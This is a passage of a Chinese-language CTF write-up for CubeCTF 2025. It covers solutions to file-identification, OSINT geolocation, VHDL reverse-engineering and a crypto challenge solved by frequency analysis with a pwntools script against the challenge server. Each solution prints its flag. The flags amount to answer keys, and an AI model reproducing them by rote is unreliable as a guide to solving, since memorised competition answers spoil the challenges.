137  - Renamed:  f_000083                       -> f_000083.mp3 (MP3 File)
138  - Unknown:  f_000084                       (Type: Unknown Binary)
139  - Unknown:  f_000085                       (Type: Unknown Binary)
140  - Unknown:  f_000086                       (Type: Unknown Binary)
141  - Unknown:  f_000087                       (Type: Unknown Binary)
142  - Renamed:  f_000088                       -> f_000088.png (PNG File)
143  - Renamed:  f_000089                       -> f_000089.png (PNG File)
144  - Unknown:  f_00008a                       (Type: Unknown Binary)
145  - Unknown:  f_00008c                       (Type: Unknown Binary)
146  - Unknown:  f_00008d                       (Type: Unknown Binary)
147  - Renamed:  f_00008e                       -> f_00008e.mp3 (MP3 File)
148  - Renamed:  f_00008f                       -> f_00008f.gz (GZ File)
149  - Renamed:  f_000090                       -> f_000090.png (PNG File)
150  - Unknown:  index                          (Type: Unknown Binary)
151
152============================================================
153                      Process Summary
154============================================================
155  - Files Renamed: 45
156  - Files Skipped (already had extension): 0
157  - Files with Unknown Type: 103
158  - Renaming Errors: 0
159
160============================================================
161                 Identified File Type Counts
162============================================================
163  - WEBP Image               : 21 file(s)
164  - JPG File                 : 10 file(s)
165  - PNG File                 : 5 file(s)
166  - MP3 File                 : 4 file(s)
167  - GZ File                  : 3 file(s)
168  - MKV File                 : 2 file(s)
169============================================================
```

然后一个个文件看在`f_00003e.webp` 找到 flag

![CubeCTF2025-3](./images/03.webp)

flag

```
🚩uscg{look_ma_i_deobfuscated_it}
```

# Misc

## Is this stego?

### Challenge

> Someone was asking us for a stego challenge, hopefully this is what they were looking for.
>
> Flag format: `cube{LAT,LON}` with only two digits after the decimal point.
>
> e.g. `cube{12.34,-56.78}`

### Solution

识图找到这篇帖子[¡Increíble experiencia en IMPACT TRADE Lite - Santiago con CARBON NEUTRAL+! | Sofia Dellachiesa](https://es.linkedin.com/posts/sofia-dellachiesa-0952ba164_carbonneutralplus-carbononeutral-huelladecarbono-activity-7155287106037178368-53Fn)

里面提到举办地点的官号[Parque Metropolitano de Santiago | LinkedIn](https://cl.linkedin.com/company/parque-metropolitano-de-santiago?trk=public_post_reshare-text)

官号下面给出了地点[Cómo llegar](https://www.bing.com/maps?where=P%C3%ADo+Nono+450+Recoleta+Regi%C3%B3n+Metropolitana+de+Santiago+CL&trk=org-locations_url)

然后在跳转后的url后面发现`cp=-33.425151~-70.628616`，这就是经纬度，因此在-33.42,-70.62的附近进行尝试，尝试几次就能得到结果

flag

```
🚩cube{-33.41,-70.61}
```

## Fairly Basic Programming Assignment

### Challenge

> We wanted the intern to learn how to code… but we’re not quite sure what he did here. Can you make any sense of what it does?
>
> Note: the flag format for this challenge is USCGCTF{EX4MPLE_FL4G}

### Solution

文件目录树如下：

text

```
1│  summerinternproject.xpr
2│
3├─summerinternproject.cache
4│  ├─compile_simlib
5│  │  ├─activehdl
6│  │  ├─modelsim
7│  │  ├─questa
8│  │  ├─riviera
9│  │  ├─vcs
10│  │  └─xcelium
11│  └─wt
12│          project.wpc
13│          xsim.wdf
14│
15├─summerinternproject.hw
16│      summerinternproject.lpr
17│
18├─summerinternproject.ip_user_files
19│      README.txt
20│
21├─summerinternproject.sim
22│  └─sim_1
23│      └─behav
24│          └─xsim
25│                  compile.bat
26│                  ctf_testbench.tcl
27│                  ctf_testbench_behav.wdb
28│                  ctf_testbench_vhdl.prj
29│                  elaborate.bat
30│                  elaborate.log
31│                  simulate.bat
32│                  simulate.log
33│                  xelab.pb
34│                  xsim.ini
35│                  xvhdl.log
36│                  xvhdl.pb
37│
38└─summerinternproject.srcs
39    ├─sim_1
40    │  └─new
41    │          ctf_testbench.vhd
42    │
43    └─sources_1
44        └─new
45                controller_ctf.vhd
46                ctf.vhd
47                datapath_ctf.vhd
48                ram.vhd
```

核心代码位于`summerinternproject.srcs`目录下

**设计源文件 (sources_1/new/)**：

1. ram.vhd: 一个可配置的同步RAM模块。
2. datapath_ctf.vhd: 数据路径单元，负责数据处理。
3. controller_ctf.vhd: 控制器单元，一个有限状态机（FSM），负责指挥数据路径。
4. ctf.vhd: 顶层模块，将控制器和数据路径连接在一起。

**仿真源文件 (sim_1/new/)**：

1. ctf_testbench.vhd: 测试平台文件，用于在仿真环境中为 ctf 模块提供输入激励。

从这个结构我们可以推断出：

- 整个设计采用了经典的**控制器-数据路径**架构。
- ctf_testbench.vhd 是解题的关键，因为它很可能包含了用于产生Flag的输入数据 din。

整个设计采用了经典的**控制器-数据路径**架构。ctf_testbench.vhd 是解题的关键，因为它包含了用于产生Flag的输入数据 din。

**深入分析VHDL代码：**

1. ram.vhd - 这个模块实现了一个 32x16 位的同步RAM

- **Generics**: w=16 (数据宽度), k=5 (地址宽度, 2^5=32个地址)。
- **Ports**: clk, addr (地址), din (输入数据), dout (输出数据), we (写使能)。

最关键的逻辑在 RAM_process 中：

vhdl

```vhdl
1if rising_edge(clk) then
2    dout <= RAM(to_integer(unsigned(addr))) AND "0000000011111111";
3    if we = '1' then
4        RAM(to_integer(unsigned(addr))) := din;
5    end if;
6end if;
```

- 写操作: 当 we 为 ‘1’ 时，将16位的 din 存入 addr 指定的位置。
- 读操作: 在每个时钟周期，它都会从 addr 读取数据，但输出 dout 之前，会与一个掩码 0x00FF 进行AND运算。**这意味着无论RAM里存储了什么，只有低8位会通过 dout 端口输出，高8位被强制清零。**

2. controller_ctf.vhd - 这是一个有5个状态的有限状态机，负责生成控制信号

- **s_start**: 初始状态，发出 ldi=‘1’ 复位计数器 i。
- **s_running**: 数据写入阶段。持续32个周期，每周期发出 eni=‘1’ (计数器自增) 和 enflag=‘1’ (使能RAM写入)。
- **s_read**: 中间状态，再次发出 ldi=‘1’ 复位计数器 i。
- **s_out**: 数据读出阶段。持续32个周期，每周期发出 eni=‘1’。
- **s_done**: 结束状态，发出 done=‘1’。

3. datapath_ctf.vhd - 这是执行数据操作的单元

- iupcount 进程: 一个由 eni 和 ldi 控制的0-31计数器 i。
- index <= (i * 5) mod 32;: **这是一个地址置换逻辑**。在读出阶段，RAM的读取地址不是顺序的 i，而是经过 (i * 5) mod 32 计算后的乱序地址。这是第二个重要的线索。
- flag_process 进程:

  - 写入时 (enflag=‘1’): RAM的地址 flag_addr 直接使用计数器 i 的值，实现了顺序写入。flag_in 连接到外部的 din。
  - 读出时 (enflag=‘0’): RAM的地址 flag_addr 使用乱序地址 index。
  - 最终计算: dout <= std_logic_vector(to_unsigned(to_integer(unsigned(flag_out)) - 32, dout’length));
    - flag_out 是从RAM读出的值（已经被屏蔽了高8位）。
    - 这行代码将 flag_out 的值减去32，然后输出到顶层端口 dout。这是第三个重要的线索。
  4. ctf_testbench.vhd - 输入数据 din

  其中有一个名为 test_data 的常量数组：

  vhdl

  ```vhdl
  1constant test_data : input_array := (
  2    x"1275", x"D453", x"9E77", x"AA9B",  --3
  3    x"0167", x"8073", x"8972", x"C053", --7
  4    x"D166", x"0850", x"1C63", x"A466", --11
  5    x"C973", x"0E75", x"1F50", x"2067", --15
  6    x"E353", x"B275", x"7F6E", x"FE64", --19
  7    x"A963", x"DA63", x"016D", x"9A7F", --23
  8    x"C07F", x"1474", x"D474", x"B99D", --27
  9    x"E370", x"C361", x"A366", x"D07F" --31
  10);
  ```

  testbench 中的进程明确地将 test_data 的值按顺序赋给了 din 信号，这正是32个输入值。

exp如下：

python

```python
1def get_flag_from_din(din_values):
2    """
3    根据给定的din输入序列，模拟VHDL电路的行为来计算最终的flag。
4
5    :param din_values: 一个包含32个整数的列表，代表输入的din序列。
6    :return: 计算出的flag字符串。
7    """
8    if len(din_values) != 32:
9        return "Error: din_values must contain exactly 32 numbers."
10
11    # 步骤 1: 模拟写入阶段，din_values就是RAM的内容
12    ram = list(din_values)
13
14    flag_chars = [] # 用来存放每个周期计算出的flag字符
15
16    print("Simulating Read & Process Phase...")
17    print("-" * 60)
18    print("i | read_addr | ram_data (hex) | masked (hex) | result_ascii | char")
19    print("-" * 60)
20
21    # 步骤 2: 模拟读出与处理阶段
22    for i in range(32):
23        # 2a: 计算乱序地址
24        read_addr = (i * 5) % 32
25
26        # 2b: 从RAM读取数据
27        ram_data = ram[read_addr]
28
29        # 2c: 屏蔽高8位 (AND 0x00FF)
30        masked_data = ram_data & 0xFF
31
32        # 2d: 减法运算
33        result_ascii = masked_data - 32
34
35        # 2e: 转换为字符
36        try:
37            flag_char = chr(result_ascii)
38        except ValueError:
39            flag_char = '?' # 如果结果不是有效的ASCII码，用'?'表示
40
41        flag_chars.append(flag_char)
42
43        # 打印每一步的中间结果
44        print(f"{i:2d}| {read_addr:9d} | 0x{ram_data:04x}         | 0x{masked_data:02x}           | {result_ascii:12d} | '{flag_char}'")
45
46    # 步骤 2f: 拼接所有字符得到最终的flag
47    final_flag = "".join(flag_chars)
48    return final_flag
49
50# ================================================================
51# 主程序入口
52# 从 ctf_testbench.vhd 提取出的数据
53# ================================================================
54din_values_from_testbench = [
55    0x1275, 0xD453, 0x9E77, 0xAA9B,
56    0x0167, 0x8073, 0x8972, 0xC053,
57    0xD166, 0x0850, 0x1C63, 0xA466,
58    0xC973, 0x0E75, 0x1F50, 0x2067,
59    0xE353, 0xB275, 0x7F6E, 0xFE64,
60    0xA963, 0xDA63, 0x016D, 0x9A7F,
61    0xC07F, 0x1474, 0xD474, 0xB99D,
62    0xE370, 0xC361, 0xA366, 0xD07F
63]
64
65# 运行模拟器
66flag = get_flag_from_din(din_values_from_testbench)
67
68print("\n" + "=" * 60)
69print(f"The calculated flag is: {flag}")
70print("=" * 60)
```

运行结果如下：

text

```
1Simulating Read & Process Phase...
2------------------------------------------------------------
3i | read_addr | ram_data (hex) | masked (hex) | result_ascii | char
4------------------------------------------------------------
5 0|         0 | 0x1275         | 0x75           |           85 | 'U'
6 1|         5 | 0x8073         | 0x73           |           83 | 'S'
7 2|        10 | 0x1c63         | 0x63           |           67 | 'C'
8 3|        15 | 0x2067         | 0x67           |           71 | 'G'
9 4|        20 | 0xa963         | 0x63           |           67 | 'C'
10 5|        25 | 0x1474         | 0x74           |           84 | 'T'
11 6|        30 | 0xa366         | 0x66           |           70 | 'F'
12 7|         3 | 0xaa9b         | 0x9b           |          123 | '{'
13 8|         8 | 0xd166         | 0x66           |           70 | 'F'
14 9|        13 | 0x0e75         | 0x75           |           85 | 'U'
1510|        18 | 0x7f6e         | 0x6e           |           78 | 'N'
1611|        23 | 0x9a7f         | 0x7f           |           95 | '_'
1712|        28 | 0xe370         | 0x70           |           80 | 'P'
1813|         1 | 0xd453         | 0x53           |           51 | '3'
1914|         6 | 0x8972         | 0x72           |           82 | 'R'
2015|        11 | 0xa466         | 0x66           |           70 | 'F'
2116|        16 | 0xe353         | 0x53           |           51 | '3'
2217|        21 | 0xda63         | 0x63           |           67 | 'C'
2318|        26 | 0xd474         | 0x74           |           84 | 'T'
2419|        31 | 0xd07f         | 0x7f           |           95 | '_'
2520|         4 | 0x0167         | 0x67           |           71 | 'G'
2621|         9 | 0x0850         | 0x50           |           48 | '0'
2722|        14 | 0x1f50         | 0x50           |           48 | '0'
2823|        19 | 0xfe64         | 0x64           |           68 | 'D'
2924|        24 | 0xc07f         | 0x7f           |           95 | '_'
3025|        29 | 0xc361         | 0x61           |           65 | 'A'
3126|         2 | 0x9e77         | 0x77           |           87 | 'W'
3227|         7 | 0xc053         | 0x53           |           51 | '3'
3328|        12 | 0xc973         | 0x73           |           83 | 'S'
3429|        17 | 0xb275         | 0x75           |           85 | 'U'
3530|        22 | 0x016d         | 0x6d           |           77 | 'M'
3631|        27 | 0xb99d         | 0x9d           |          125 | '}'
37
38============================================================
39The calculated flag is: USCGCTF{FUN_P3RF3CT_G00D_AW3SUM}
40============================================================
```

flag

```
🚩USCGCTF{FUN_P3RF3CT_G00D_AW3SUM}
```

# Crypto

## Incantation

### Challenge

> While walking through a meadow, you find a magical book on the ground. The letters seem to be dancing off the page, dancing to a rhythm of a song you used to know, but you can’t quite make them out.
>
> nc incantation.chal.cubectf.com 5757

### Solution

附件是ELF程序，先upx脱壳然后逆向得到主函数的伪代码如下：

c

```c
1int __fastcall main(int argc, const char **argv, const char **envp)
2{
3  const char *s; // r13
4  size_t v5; // rbx
5  unsigned int seed; // eax
6  const char *s_1; // r14
7  char v8; // al
8  int v9; // eax
9  _BYTE __abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXY[72]; // [rsp+0h] [rbp-78h] BYREF
10  unsigned __int64 v11; // [rsp+48h] [rbp-30h]
11
12  v11 = __readfsqword(0x28u);
13  if ( argc == 2 )
14  {
15    s = argv[1];
16    qmemcpy(
17      __abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXY,
18      " _abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ{}",
19      0x42uLL);
20    v5 = strlen(s);
21    seed = time(0LL);
22    srand(seed);
23    while ( 1 )
24    {
25      putc(13, _bss_start);
26      if ( v5 )
27      {
28        s_1 = s;
29        do
30        {
31          v8 = *s_1++;
32          __abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXY[0] = v8;
33          v9 = rand();
34          putc((char)__abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXY[v9 % 0x42uLL], _bss_start);
35        }
36        while ( s_1 != &s[v5] );
37      }
38      fflush(_bss_start);
39      usleep(0x2710u);
40    }
41  }
42  __fprintf_chk(stderr, 2LL, "Usage: %s <flag>\n", *argv);
43  return 1;
44}
```

这道题将flag字符与一个看似随机的字符流混合在一起。乍一看，由于rand()函数的种子time(0)难以精确预测，似乎无法破解，但真正的漏洞并不在随机数生成本身，而在于flag字符如何影响输出流，这导致了一个可以被统计分析利用的、微妙的频率偏差。

**核心加密逻辑**

在程序的无限循环中，每一轮都会完整遍历一次flag。对于flag的第i个字符（flag[i]），程序会执行以下操作：

1. 临时修改字符集：程序内部有一个包含66个字符的固定字符集charset (” _abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ{}”)。在处理flag[i]时，程序会把charset的第0个字符（原本是_）临时替换为flag[i]。
2. 生成随机索引：调用rand()生成一个随机数，然后通过取模运算rand() % 66得到一个0到65之间的索引idx。
3. 打印字符：程序打印出被临时修改后的charset[idx]。

**关键漏洞：双倍频率偏差 (Frequency Bias)**

假设flag[i]是字符’c’，它在原始charset中的索引是5。
当程序处理到flag[i]时，charset临时变成了{‘c’, ’ ’, ’_’, ‘a’, ‘b’, ‘c’, …}。

- **机会1**：如果rand() % 66的结果是0，程序会打印charset[0]，也就是被替换进去的’c’。
- **机会2**：如果rand() % 66的结果是5，程序会打印charset[5]，这仍然是原始字符集中的’c’。

**结论**：

- 真正的flag[i]字符有**两个**随机数结果（0和它自己的原始索引）可以导致它被打印。
- 任何其他字符都只有**一个**随机数结果（它自己的原始索引）可以导致它被打印。

由于rand()的输出在统计上是均匀分布的，这意味着在经过足够多的轮次后，真正的flag[i]字符出现的频率，会**显著高于**任何其他单个字符，理论上是**其他字符频率的两倍**。

因此只需要收集足够多的乱码输出，然后对每一列进行频率统计即可。

python

```python
1#!/usr/bin/env python3
2from pwn import *
3from collections import Counter
4import time
5
6# --- 配置 ---
7HOST = "incantation.chal.cubectf.com"
8PORT = 5757
9# 增加收集时间以确保统计结果的稳定性
10COLLECTION_DURATION = 60
11
12p = None
13try:
14    log.info(f"连接到 {HOST}:{PORT}...")
15    p = remote(HOST, PORT)
16
17    # --- 1. 动态确定 Flag 长度 (使用累积缓冲) ---
18    log.info("正在动态确定 Flag 长度...")
19    buffer = b''
20    try:
21        start_time = time.time()
22        while buffer.count(b'\r') < 2:
23            if time.time() - start_time > 10:
24                raise Exception("超时：10秒内未能接收到足够数据")
25
26            chunk = p.recv(128, timeout=10)
27            if not chunk:
28                raise Exception("连接关闭或未收到数据")
29            buffer += chunk
30
31        first_r_index = buffer.find(b'\r')
32        second_r_index = buffer.find(b'\r', first_r_index + 1)
33        flag_len = second_r_index - first_r_index - 1
34
35        if flag_len <= 0: raise Exception(f"计算出的Flag长度不合法: {flag_len}")
36        log.success(f"成功确定 Flag 长度为: {flag_len}")
37
38    except Exception as e:
39        log.error(f"确定Flag长度时出错: {e}")
40        if p: p.close()
41        exit(1)
42
43    # --- 2. 收集数据进行统计 ---
44    counts = [Counter() for _ in range(flag_len)]
45
46    log.info(f"开始收集数据，持续 {COLLECTION_DURATION} 秒... (请耐心等待)")
47    prog = log.progress("数据收集中")
48
49    start_time = time.time()
50    rounds = 0
51    while time.time() - start_time < COLLECTION_DURATION:
52        try:
53            # 持续将数据读入缓冲区
54            buffer += p.recv(4096, timeout=1)
55
56            # 处理缓冲区中所有完整的轮次
57            while True:
58                r_index = buffer.find(b'\r')
59                if r_index == -1 or len(buffer) < r_index + 1 + flag_len:
60                    break # 如果找不到'\r'或数据不完整，则等待更多数据
61
62                line = buffer[r_index + 1 : r_index + 1 + flag_len].decode(errors='ignore')
63
64                if len(line) == flag_len:
65                    for i in range(flag_len):
66                        counts[i][line[i]] += 1
67                    rounds += 1
68                    prog.status(f"已收集 {rounds} 轮数据")
69
70                # 从buffer中移除已处理的数据
71                buffer = buffer[r_index + 1:]
72
73        except EOFError:
74            log.warning("连接在收集数据时关闭。")
75            break
76        except Exception:
77            pass
78
79    prog.success(f"数据收集完成，共 {rounds} 轮。")
80
81    # --- 3. 分析数据并构建flag ---
82    if rounds < 50:
83        log.warning(f"收集到的数据轮次较少 ({rounds})，结果可能不准确。")
84        if rounds == 0: exit(1)
85
86    log.info("正在分析频率并构建 Flag...")
87    flag = []
88    print("-" * 40)
89    print("位置 | 最高频字符 (次数) | 次高频字符 (次数)")
90    print("-" * 40)
91    for i in range(flag_len):
92        if not counts[i]:
93            flag.append('?')
94            continue
95
96        top_two = counts[i].most_common(2)
97        most_frequent_char = top_two[0][0]
98        flag.append(most_frequent_char)
99
100        # 打印置信度检查信息
101        if len(top_two) > 1:
102            print(f"{i:<4} | '{top_two[0][0]}' ({top_two[0][1]:<5})     | '{top_two[1][0]}' ({top_two[1][1]:<5})")
103        else:
104            print(f"{i:<4} | '{top_two[0][0]}' ({top_two[0][1]:<5})     | (无)")
105
106    print("-" * 40)
107    final_flag = "".join(flag)
108    log.success(f"分析完成！Flag: {final_flag}")
109
110finally:
111    if p:
112        p.close()
```

运行结果如下：

text

```
1┌──(kali㉿kali)-[~/桌面]
2└─$ python exp.py
3[*] 连接到 incantation.chal.cubectf.com:5757...
4[+] Opening connection to incantation.chal.cubectf.com on port 5757: Done
5[*] 正在动态确定 Flag 长度...
6[+] 成功确定 Flag 长度为: 40
7[*] 开始收集数据，持续 60 秒... (请耐心等待)
8[+] 数据收集中: 数据收集完成，共 2953 轮。
9[!] 连接在收集数据时关闭。
10[*] 正在分析频率并构建 Flag...
11----------------------------------------
12位置 | 最高频字符 (次数) | 次高频字符 (次数)
13----------------------------------------
140    | 'c' (73   )     | 'b' (60   )
151    | 'u' (85   )     | '6' (64   )
162    | 'b' (106  )     | 'k' (60   )
173    | 'e' (90   )     | '6' (59   )
184    | '{' (76   )     | 'Q' (61   )
195    | '4' (98   )     | 'g' (60   )
206    | 'b' (81   )     | 'z' (64   )
217    | 'r' (101  )     | 't' (60   )
228    | '4' (79   )     | 'n' (63   )
239    | 'c' (78   )     | 'I' (62   )
2410   | '4' (102  )     | 'Q' (63   )
2511   | 'd' (82   )     | 'E' (61   )
2612   | '4' (78   )     | 'S' (60   )
2713   | 'b' (92   )     | 'E' (59   )
2814   | 'r' (86   )     | 'L' (67   )
2915   | '4' (88   )     | 'd' (69   )
3016   | '_' (99   )     | 'Z' (55   )
3117   | 's' (105  )     | 'K' (64   )
3218   | 'h' (97   )     | 'c' (57   )
3319   | '3' (86   )     | 'I' (58   )
3420   | 'z' (83   )     | '1' (59   )
3521   | '4' (85   )     | 'z' (59   )
3622   | 'm' (105  )     | '8' (54   )
3723   | '_' (87   )     | 'c' (58   )
3824   | 'p' (95   )     | '}' (64   )
3925   | 'r' (90   )     | '6' (60   )
4026   | '3' (84   )     | 'U' (60   )
4127   | 's' (89   )     | 'X' (61   )
4228   | 't' (91   )     | 'U' (63   )
4329   | '0' (81   )     | 'x' (60   )
4430   | '_' (100  )     | 'r' (60   )
4531   | '9' (113  )     | 'x' (65   )
4632   | '8' (93   )     | 'T' (60   )
4733   | 'f' (81   )     | 'X' (58   )
4834   | '8' (90   )     | 'c' (70   )
4935   | '1' (101  )     | 'Y' (62   )
5036   | '4' (69   )     | 'w' (62   )
5137   | 'f' (75   )     | 'C' (67   )
5238   | 'f' (87   )     | 'u' (61   )
5339   | '}' (89   )     | 'Y' (64   )
54----------------------------------------
55[+] 分析完成！Flag: cube{4br4c4d4br4_sh3z4m_pr3st0_98f814ff}
56[*] Closed connection to incantation.chal.cubectf.com port 5757
```

flag

```
🚩cube{4br4c4d4br4_sh3z4m_pr3st0_98f814ff}
```
